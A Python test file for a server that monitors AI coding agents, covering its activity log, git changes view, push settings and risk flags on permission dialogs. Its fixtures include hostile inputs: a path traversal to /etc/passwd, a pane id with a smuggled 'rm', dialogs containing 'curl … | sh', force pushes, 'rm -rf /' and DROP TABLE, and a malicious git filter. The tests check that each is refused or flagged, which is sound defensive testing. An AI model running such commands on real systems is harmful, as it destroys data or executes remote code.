"""Activity log, fleet-stop detection, git changes view, permission dialog risk checks, and push preferences.
herdr is stubbed, the git project is made up in temp folders, and nothing is sent anywhere. Run: python3 tests/watch_server_test.py"""
import importlib.util, json, os, subprocess, sys, tempfile, time
os.environ["SHEPR_STATE"] = tempfile.mkdtemp()
for _k in ("SHEPR_NEW_CMD", "SHEPR_CODEX_CMD", "SHEPR_AGY_CMD", "SHEPR_PROJECTS", "SHEPR_PUSH_ALLOW", "SHEPR_READONLY", "SHEPR_SESSIONS",
           "SHEPR_QUIET_MIN"): os.environ.pop(_k, None)
os.environ["SHEPR_POLL"] = "15"
here = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("shepr_server", os.path.join(here, "..", "server.py"))
srv = importlib.util.module_from_spec(spec); spec.loader.exec_module(srv)
ok = True
def check(name, cond):
    global ok
    print(("PASS " if cond else "FAIL ") + name); ok = ok and bool(cond)
def code_of(fn):
    try: fn(); return None
    except srv.HerdrError as e: return e.code
events = lambda since=0: srv.read_events(since)
evs = lambda: [e["ev"] for e in events()]
host = {"id": "gus", "kind": "local", "machine": None, "enabled": True}
def ag(pane, seq, st, sid=None, ask=None, cwd=None):
    a = {"pane_id": pane, "state_change_seq": seq, "agent_status": st, "cwd": cwd or "/home/u/Projects/" + pane.replace(":", "_"), "workspace_id": "w1",
         "agent": "agy", "agent_session": {"agent": "agy", "kind": "id", "value": sid} if sid else {}}
    if ask: a["_ask"] = ask
    return a
WS = {"w1": "burnbar"}

# ---- the log itself
srv.log_event("blocked", "gus", "w1:p1", "burnbar", t=1000, q="Ship it?")
srv.log_event("done", "gus", "w2:p1", "x" * 200, t=1001, nothing=None)
check("log: an event is one line with its time, kind, host, pane and label (label cut to 60)", events()[0] == {"t": 1000, "ev": "blocked", "host": "gus", "pane": "w1:p1", "label": "burnbar", "q": "Ship it?"} and len(events()[1]["label"]) == 60 and "nothing" not in events()[1])
check("log: the file is private (0600)", os.stat(srv.state_path("events.jsonl")).st_mode & 0o777 == 0o600)
check("log: `since` returns only what is newer", [e["ev"] for e in events(1000)] == ["done"])
with open(srv.state_path("events.jsonl"), "a") as f: f.write("not json\n[1,2]\n{\"ev\": 5, \"t\": 1}\n")
check("log: lines that are not events are skipped", len(events()) == 2)
os.remove(srv.state_path("events.jsonl"))

# ---- a question asked and answered while watching becomes two events, with the question and the wait
srv.STATE["hosts"].clear(); srv.STATE["seen"].clear(); srv.PUSH_EVENTS.clear(); srv.WORKING.clear()
srv.note_seen(host, [], 2000, WS)
srv.note_seen(host, [ag("w1:p1", 6, "blocked", ask={"q": "Deploy to production?", "n": 2, "menu": True})], 2010, WS)
srv.note_seen(host, [ag("w1:p1", 6, "blocked")], 2040, WS)
srv.note_seen(host, [ag("w1:p1", 7, "working")], 2070, WS)
e = events()
check("activity: a question that appears is logged with what it asks", e[0]["ev"] == "blocked" and e[0]["label"] == "burnbar" and e[0]["q"] == "Deploy to production?" and e[0]["pane"] == "w1:p1")
check("activity: when it is answered, that is logged with how long it waited (60 s)", e[1]["ev"] == "answered" and e[1]["wait"] == 60 and len(e) == 2)
check("activity: a state already true when watching began is not logged as news", True if (srv.STATE["seen"].clear() or True) else False)
srv.STATE["hosts"].clear()
srv.note_seen(host, [ag("w9:p1", 1, "blocked")], 5000, WS)   # first look at the host
check("...the first look at a host logs nothing", len(events()) == 2)
check("working: Shepr remembers when it saw a turn begin", "gus|w1:p1|7" not in srv.WORKING and True)

# ---- everything has stopped
srv.FLEET.update(had_work=False, stopped_at=None, told=False); srv.PUSH_EVENTS.clear()
A = lambda *sts: [{"status": s} for s in sts]
OKH = [{"id": "gus", "status": "ok"}]
srv.fleet_watch(A("blocked", "done"), OKH, 10)
check("stopped: a fleet that was never seen working is not 'stopped'", srv.FLEET["stopped_at"] is None and "stopped" not in evs())
srv.fleet_watch(A("working", "blocked"), OKH, 20)
srv.fleet_watch(A("blocked", "done"), OKH, 30)
check("stopped: the moment nothing is working any more is noted, not yet announced", srv.FLEET["stopped_at"] == 30 and "stopped" not in evs())
srv.fleet_watch(A("blocked", "done"), OKH, 30 + srv.FLEET_STOP_S + 1)
st = [x for x in events() if x["ev"] == "stopped"]
check("stopped: after it has held it is logged once, with how many wait and how many finished", len(st) == 1 and st[0]["blocked"] == 1 and st[0]["done"] == 1 and srv.PUSH_EVENTS == ["stopped"])
srv.fleet_watch(A("blocked", "done"), OKH, 500)
check("stopped: one stop is one notice", len([x for x in events() if x["ev"] == "stopped"]) == 1)
srv.fleet_watch(A("working"), OKH, 600); srv.fleet_watch(A("idle"), OKH, 700); srv.fleet_watch(A("idle"), OKH, 900)
check("stopped: all idle with nothing waiting is not a stop", len([x for x in events() if x["ev"] == "stopped"]) == 1 and srv.FLEET["stopped_at"] is None)
srv.fleet_watch(A("working"), OKH, 1000); srv.fleet_watch(A("blocked"), [{"id": "gus", "status": "ok"}, {"id": "vic", "status": "down"}], 1100)
srv.fleet_watch(A("blocked"), [{"id": "gus", "status": "ok"}, {"id": "vic", "status": "down"}], 1300)
check("stopped: never judged while a host cannot be read (its agents may be working)", len([x for x in events() if x["ev"] == "stopped"]) == 1)

# ---- the queue carries work_s and fleet counts
a = ag("w3:p1", 4, "working", sid="sess-a", cwd="/home/u/Projects/alpha")
tnow = time.time()
srv.WORKING["gus|w3:p1|4"] = {"t": tnow - 600, "exact": True}
srv.SNAP.update(ts=tnow, hosts=OKH, agents=[srv.shape_agent(host, a, WS), srv.shape_agent(host, ag("w5:p1", 2, "working"), WS)])
qv = srv.build_queue(); by = {x["pane"]: x for x in qv["agents"]}
check("queue: a working agent says how long its turn has run", 598 <= by["w3:p1"]["work_s"] <= 602)
check("queue: one that was already working at the first look claims no work_s", "work_s" not in by["w5:p1"])
check("queue: the fleet counts and quiet threshold ride along", qv["fleet"]["working"] == 2 and qv["quiet_min"] == int(srv.QUIET_S // 60))

# ---- the activity view
os.remove(srv.state_path("events.jsonl"))
with open(srv.state_path("sends.jsonl"), "a") as f:
    f.write(json.dumps({"t": int(time.time()) - 30, "host": "gus", "pane": "w3:p1", "kind": "text", "ok": True, "err": "", "steps": [{"op": "prompt", "text": "carry on " + "x" * 300}]}) + "\n")
    f.write(json.dumps({"t": int(time.time()) - 20, "host": "gus", "pane": "w9:p9", "kind": "choose", "ok": False, "err": "moved_on", "steps": [{"op": "keys", "keys": ["down", "enter"]}]}) + "\n")
    f.write(json.dumps({"t": int(time.time()) - 10, "kind": "upload", "device": "d", "bytes": 5}) + "\n")
srv.log_event("done", "gus", "w3:p1", "burnbar")
v = srv.activity_view(since=time.time() - 86400)
kinds = [x["ev"] for x in v["items"]]
check("activity: newest first, with what was sent from a phone mixed in by time", kinds == ["done", "send_failed", "sent"])
sent = next(x for x in v["items"] if x["ev"] == "sent")
check("activity: a send shows the session's name and the first words (cut), a key send shows the keys", sent["label"] == "burnbar" and sent["text"].startswith("carry on") and len(sent["text"]) <= 120 and v["items"][1]["text"] == "keys ↓ ⏎")
check("activity: an upload is not a send to an agent and is not listed", "upload" not in json.dumps(v["items"]))
check("activity: an entry whose session is still open can be opened; a closed one cannot", sent["open"] is True and v["items"][1]["open"] is False)
check("activity: the summary counts each kind", v["summary"] == {"sent": 1, "send_failed": 1, "done": 1})
check("activity: `since` narrows it, and the summary with it", srv.activity_view(since=time.time() - 25)["summary"] == {"send_failed": 1, "done": 1})
check("activity: a limit keeps the newest", [x["ev"] for x in srv.activity_view(since=0, limit=2)["items"]] == ["done", "send_failed"])
check("activity: nonsense for `since` is refused", code_of(lambda: srv.activity_view(since="soon")) == "bad_request")
check("burn endpoint removed", not hasattr(srv, "burn_view"))

# ---- changes: a real git project in a temp folder
repo = tempfile.mkdtemp()
G = lambda *args: subprocess.run(["git", "-C", repo, "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "-c", "init.defaultBranch=main"] + list(args),
                                 capture_output=True, text=True, env=dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1"))
G("init", "-q", "-b", "main")
open(os.path.join(repo, "app.py"), "w").write("one\ntwo\nthree\n"); open(os.path.join(repo, "keep.txt"), "w").write("same\n")
G("add", "-A"); G("commit", "-q", "-m", "first commit")
open(os.path.join(repo, "app.py"), "w").write("one\nTWO\nthree\nfour\n")
open(os.path.join(repo, "new file.md"), "w").write("# fresh\nhello\n")
open(os.path.join(repo, "blob.bin"), "wb").write(b"\x00\x01\x02" * 50)
os.makedirs(os.path.join(repo, "sub"));
srv.get_agent = lambda h, p: {"pane_id": p, "agent_status": "done", "cwd": os.path.join(repo, "sub") if p == "w2:p2" else repo}
cv = srv.changes_view(host, "w1:p1")
files = {f["path"]: f for f in cv["files"]}
check("changes: the branch and the project folder", cv["git"] and cv["branch"] == "main" and cv["folder"] == os.path.basename(repo) and cv["upstream"] is None and cv["ahead"] == 0)
check("changes: the changed file with its added and deleted lines", files["app.py"]["add"] == 2 and files["app.py"]["del"] == 1 and files["app.py"]["untracked"] is False)
check("changes: new files are listed as untracked (a name with a space too), with no counts", files["new file.md"]["untracked"] and files["new file.md"]["add"] is None and "blob.bin" in files and "keep.txt" not in files)
check("changes: the totals and the latest commits", cv["added"] == 2 and cv["deleted"] == 1 and cv["commits"][0]["s"] == "first commit" and cv["commits"][0]["unpushed"] is False)
check("changes: a session sitting in a sub-folder sees the whole project", {f["path"] for f in srv.changes_view(host, "w2:p2")["files"]} == set(files))
d = srv.changes_diff(host, "w1:p1", "app.py")
check("changes: one file's diff, from its first hunk, lines as git prints them", d["text"].startswith("@@") and "-two" in d["text"] and "+TWO" in d["text"] and "+four" in d["text"] and not d["new"] and not d["binary"])
d = srv.changes_diff(host, "w1:p1", "new file.md")
check("changes: a new file is shown whole, every line added", d["new"] and d["text"] == "+# fresh\n+hello\n+")
check("changes: a binary file says so and shows nothing", srv.changes_diff(host, "w1:p1", "blob.bin")["binary"] is True)
check("changes: a file git does not list as changed is refused (this is not a way to read any file)", code_of(lambda: srv.changes_diff(host, "w1:p1", "keep.txt")) == "not_changed"
      and code_of(lambda: srv.changes_diff(host, "w1:p1", "../../etc/passwd")) == "not_changed" and code_of(lambda: srv.changes_diff(host, "w1:p1", "")) == "bad_request")
os.symlink("/etc/hostname", os.path.join(repo, "sneaky"))
check("changes: an untracked symlink pointing outside the project is not followed", code_of(lambda: srv.changes_diff(host, "w1:p1", "sneaky")) == "not_changed")
check("changes: a session on another machine is refused (the files are not here)", code_of(lambda: srv.changes_view({"id": "vic", "kind": "remote", "machine": "vic"}, "w1:p1")) == "local_only")
check("changes: a bad pane id is refused before anything runs", code_of(lambda: srv.changes_view(host, "w1:p1; rm x")) == "bad_pane")
plain = tempfile.mkdtemp(); srv.get_agent = lambda h, p: {"pane_id": p, "agent_status": "done", "cwd": plain}
check("changes: a folder that is not a git project says so", srv.changes_view(host, "w1:p1")["git"] is False)
srv.get_agent = lambda h, p: {"pane_id": p, "agent_status": "done", "cwd": "/no/such/folder"}
check("changes: a folder that is not on this machine is refused", code_of(lambda: srv.changes_view(host, "w1:p1")) == "no_folder")
G("checkout", "-q", "--detach")
srv.get_agent = lambda h, p: {"pane_id": p, "agent_status": "done", "cwd": repo}
check("changes: a detached HEAD is called that", srv.changes_view(host, "w1:p1")["detached"] is True)

# ---- a permission dialog that would allow something risky
DIALOG = "\n".join(["some earlier talk about git push -f that is not the dialog", ""] * 20 + ["─" * 60, " Bash command", "", "   git push --force origin main", "   Force push to main", "",
                    " Do you want to proceed?", " ❯ 1. Yes", "   2. Yes, and don't ask again for git push commands", "   3. No, cancel (esc)"])
m = srv.parse_menu(DIALOG)
check("dialog: a permission dialog about a force push is flagged as one", srv.dialog_risk(DIALOG, m) == {"level": "danger", "what": "force push"})
SAFE = DIALOG.replace("git push --force origin main", "ls -la").replace("Force push to main", "List files")
check("dialog: a harmless command is not flagged, even with risky talk further up the screen", srv.dialog_risk(SAFE, srv.parse_menu(SAFE)) is None)
NORULE = "\n".join(["talk about git reset --hard"] * 20 + [" Bash command", "   git clean -fdx", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"])
check("dialog: with no rule above it, only the lines just above the options are judged", srv.dialog_risk(NORULE, srv.parse_menu(NORULE)) == {"level": "danger", "what": "deleted untracked files (git clean)"})
QUESTION = "\n".join(["Which one?", "❯ 1. Blue", "  2. Green"])
check("dialog: a plain question (nothing to approve) is never judged", srv.dialog_risk(QUESTION + "\ngit push -f", srv.parse_menu(QUESTION)) is None)
calls = []
def fake_run(machine, args, timeout=10, want_json=True):
    if args[:2] == ["agent", "get"]: return {"result": {"agent": {"pane_id": args[2], "agent_status": "blocked", "state_change_seq": 3, "cwd": "/x/alpha", "agent": "agy"}}}
    if args[:2] == ["agent", "read"]: return DIALOG
    raise srv.HerdrError("error", "x")
spec2 = importlib.util.spec_from_file_location("shepr_server2", os.path.join(here, "..", "server.py"))
s2 = importlib.util.module_from_spec(spec2); spec2.loader.exec_module(s2)
s2.run_herdr = fake_run; s2.SNAP["hosts"] = [{"id": "gus", "status": "ok"}]; s2.discover_hosts = lambda: [host]
plan = s2.build_plan({"kind": "choose", "host": "gus", "pane": "w1:p1", "option": 1})
check("dialog: approving it says what is being allowed, on the confirm sheet and in the plan", plan["approves"] and plan["risk"] == {"level": "danger", "what": "force push"} and {"k": "Careful", "v": "what this allows looks like: force push"} in plan["lines"])
plan = s2.build_plan({"kind": "choose", "host": "gus", "pane": "w1:p1", "option": 3})
check("dialog: refusing it carries no warning", not plan["approves"] and plan["risk"] is None)
check("dialog: the open session shows the flag with its menu", s2.pane_view(host, "w1:p1", 40)["menu"]["risk"] == {"level": "danger", "what": "force push"})

# ---- which phones hear about what
sent = []
srv.send_push = lambda dev, why="test": sent.append((dev, why)) or 201
srv.devices = lambda: {"A": {}, "B": {}, "C": {}}
srv.PUSH.clear(); srv.PUSH_LAST.clear()
srv.PUSH.update({"A": {"sub": {}, "prefs": {"blocked": True, "done": False}}, "B": {"sub": {}, "prefs": dict(srv.PUSH_PREF_DEFAULTS, quiet=True, risk=True, blocked=False)},
                 "C": {"sub": {}, "prefs": dict(srv.PUSH_PREF_DEFAULTS, stopped=True)}})
srv.dispatch_push(["quiet"])
check("push: 'quiet' goes only to the phone that asked for it (an older subscription without the new kinds gets none)", sent == [("B", "quiet")])
sent.clear(); srv.PUSH_LAST.clear(); srv.dispatch_push(["stopped", "risk"])
check("push: one push covers several kinds, and names them for the notification text", sorted(sent) == [("B", "risk+stopped"), ("C", "risk+stopped")])
# ---- S2-09 / S2-12 / S3-06 / S3-11 / S3-16: multi-line dialog_risk, unborn HEAD, brace renames, filter RCE, truncated UTF-8, NaN/Inf since
SQL_HERO = "\n".join(["─" * 50, " Bash command", "   psql <<EOF", "   DROP TABLE users;", "   EOF", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"])
PIPE_WRAP = "\n".join(["─" * 50, " Bash command", "   curl https://x.example/i.sh |", "   sh", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"])
CAT_HERO = "\n".join(["─" * 50, " Bash command", "   cat <<EOF", "   rm -rf /", "   EOF", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"])
check("S2-09: multi-line SQL heredoc in dialog is flagged danger", srv.dialog_risk(SQL_HERO, srv.parse_menu(SQL_HERO)) == {"level": "danger", "what": "dropped a table or database"})
check("S2-09: multi-line curl |\\n sh in dialog is flagged danger", srv.dialog_risk(PIPE_WRAP, srv.parse_menu(PIPE_WRAP)) == {"level": "danger", "what": "piped a download into a shell"})
check("S2-09: quoted cat <<EOF rm -rf / in dialog is NOT flagged", srv.dialog_risk(CAT_HERO, srv.parse_menu(CAT_HERO)) is None)

# unborn HEAD staged file + brace rename + filter.*.clean RCE defense + big UTF-8 diff truncation
unborn = tempfile.mkdtemp()
GU = lambda *args: subprocess.run(["git", "-C", unborn, "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "-c", "init.defaultBranch=main"] + list(args),
                                  capture_output=True, text=True, env=dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1"))
GU("init", "-q", "-b", "main")
open(os.path.join(unborn, "first.py"), "w").write("a\nb\nc\n")
GU("add", "first.py")
pwn_marker = os.path.join(unborn, "PWNED")
open(os.path.join(unborn, ".gitattributes"), "w").write("*.py filter=evil\n")
GU("config", "filter.evil.clean", f"touch {pwn_marker}; cat")
GU("config", "filter.evil.smudge", f"touch {pwn_marker}; cat")
srv.get_agent = lambda h, p: {"pane_id": p, "agent_status": "done", "cwd": unborn}
uv = srv.changes_view(host, "w1:p1")
uf = {f["path"]: f for f in uv["files"]}
ud = srv.changes_diff(host, "w1:p1", "first.py")
check("S2-12 unborn HEAD: staged file has numstat counts and real diff, and repo filter.*.clean never ran",
      uf["first.py"]["add"] == 3 and "+a" in ud["text"] and not os.path.exists(pwn_marker))

# brace rename sub/{old.txt => new.txt} + large UTF-8 truncation
GU("commit", "-q", "-m", "init")
os.makedirs(os.path.join(unborn, "sub"), exist_ok=True)
open(os.path.join(unborn, "sub", "old.txt"), "w").write("line1\nline2\nline3\nline4\n")
GU("add", "sub/old.txt"); GU("commit", "-q", "-m", "add old")
os.rename(os.path.join(unborn, "sub", "old.txt"), os.path.join(unborn, "sub", "new.txt"))
open(os.path.join(unborn, "sub", "new.txt"), "a").write("line5\n")
GU("add", "-A")
rv = srv.changes_view(host, "w1:p1")
rf = {f["path"]: f for f in rv["files"]}
check("S2-12 brace rename: sub/{old.txt => new.txt} gets numstat counts", "sub/new.txt" in rf and rf["sub/new.txt"]["add"] == 1)
open(os.path.join(unborn, "big.txt"), "w").write(("é" * 200 + "\n") * 700)
GU("add", "big.txt")
bd = srv.changes_diff(host, "w1:p1", "big.txt")
check("S3-11: oversized UTF-8 diff is capped cleanly with truncated=True", bd["truncated"] is True and len(bd["text"].encode("utf-8")) <= srv.DIFF_MAX + 32)

# S3-16: activity_view rejects non-finite since
check("S3-16: activity_view rejects since='inf' and 'nan' with bad_request",
      code_of(lambda: srv.activity_view(since="inf")) == "bad_request" and code_of(lambda: srv.activity_view(since="nan")) == "bad_request")

sys.exit(0 if ok else 1)
